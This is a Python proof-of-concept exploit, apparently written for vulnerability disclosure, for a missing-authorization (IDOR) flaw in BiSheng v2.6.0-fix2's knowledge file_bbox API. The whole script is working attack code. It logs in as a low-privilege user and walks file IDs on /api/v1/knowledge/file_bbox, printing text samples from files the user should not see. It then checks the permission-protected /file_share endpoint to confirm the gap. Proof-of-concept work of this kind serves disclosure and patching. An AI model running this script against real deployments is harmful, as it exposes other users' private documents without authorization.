#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# PoC — BiSheng v2.6.0-fix2 knowledge file_bbox IDOR (CWE-862, CVSS 6.5)
# Dynamically verified 2026-11-22 against BiSheng v2.6.0-fix2.

import http.cookiejar
import json
import os
import sys
import urllib.error
import urllib.request

BASE = os.environ.get("BISHENG_BASE", "http://127.0.0.1:7860").rstrip("/")
USER = os.environ.get("BISHENG_USERNAME", "")
PASSWORD = os.environ.get("BISHENG_PASSWORD", "")
CAPTCHA_KEY = os.environ.get("BISHENG_CAPTCHA_KEY", "")
CAPTCHA = os.environ.get("BISHENG_CAPTCHA", "")
START = int(os.environ.get("BISHENG_START_ID", "1"))
END = int(os.environ.get("BISHENG_END_ID", "50"))
MARKER = "BISHENG_MARKER_FILE_BBOX_IDOR"

JAR = http.cookiejar.CookieJar()
OPENER = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(JAR))


def call(method, path, body=None):
    data = None if body is None else json.dumps(body).encode("utf-8")
    req = urllib.request.Request(BASE + path, data=data, method=method)
    if data is not None:
        req.add_header("Content-Type", "application/json")
    try:
        with OPENER.open(req, timeout=60) as resp:
            return resp.status, resp.read()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read()


def envelope(raw):
    try:
        parsed = json.loads(raw.decode("utf-8", "replace"))
    except Exception:
        return None, None, None
    return parsed.get("status_code"), parsed.get("status_message"), parsed.get("data")


def main():
    if not USER or not PASSWORD:
        print("Set BISHENG_USERNAME and BISHENG_PASSWORD (a low-privilege account).")
        return 2

    login = {"user_name": USER, "password": PASSWORD}
    if CAPTCHA_KEY and CAPTCHA:
        login["captcha_key"] = CAPTCHA_KEY
        login["captcha"] = CAPTCHA
    status, raw = call("POST", "/api/v1/user/login", login)
    code, msg, _ = envelope(raw)
    print("[*] login: HTTP %s status_code %s %s" % (status, code, msg or ""))
    if code != 200:
        print("    login failed; set BISHENG_CAPTCHA_KEY/BISHENG_CAPTCHA if the")
        print("    deployment requires a captcha, or use a browser session.")
        return 3

    status, raw = call("GET", "/api/v1/user/info")
    code, msg, data = envelope(raw)
    me = data.get("user_id") if isinstance(data, dict) else None
    print("[*] identity: HTTP %s status_code %s user_id %s" % (status, code, me))
    print("[*] local run marker: %s" % MARKER)

    hits = []
    for file_id in range(START, END + 1):
        path = "/api/v1/knowledge/file_bbox?file_id=%d" % file_id
        status, raw = call("GET", path)
        code, msg, data = envelope(raw)
        if code == 500:
            state = "absent"
        elif code == 200 and data is None:
            state = "present-without-bbox"
        elif code == 200 and isinstance(data, dict) and data:
            blocks = len(data)
            sample = ""
            first = next(iter(data.values()), None)
            if isinstance(first, dict) and isinstance(first.get("text"), str):
                sample = first["text"][:60]
            state = "present-with-bbox blocks=%d sample=%r" % (blocks, sample)
            hits.append(file_id)
        else:
            state = "other"
        print("[*] file_id=%d: HTTP %s status_code %s %s" % (file_id, status, code, state))

    if hits:
        target = hits[0]
        status, raw = call("GET", "/api/v1/knowledge/file_share?file_id=%d" % target)
        code, msg, _ = envelope(raw)
        print("[*] control /file_share file_id=%d: HTTP %s status_code %s %s"
              % (target, status, code, msg or ""))
        print("    A business 403 here, next to a 200 from /file_bbox above,")
        print("    shows the same caller is denied by the permission-checked")
        print("    sibling endpoint for the same file.")
    else:
        print("[*] no bbox-bearing file ids in the scanned range; widen the")
        print("    range or use a file id known to have a bbox object.")
    return 0


if __name__ == "__main__":
    sys.exit(main())
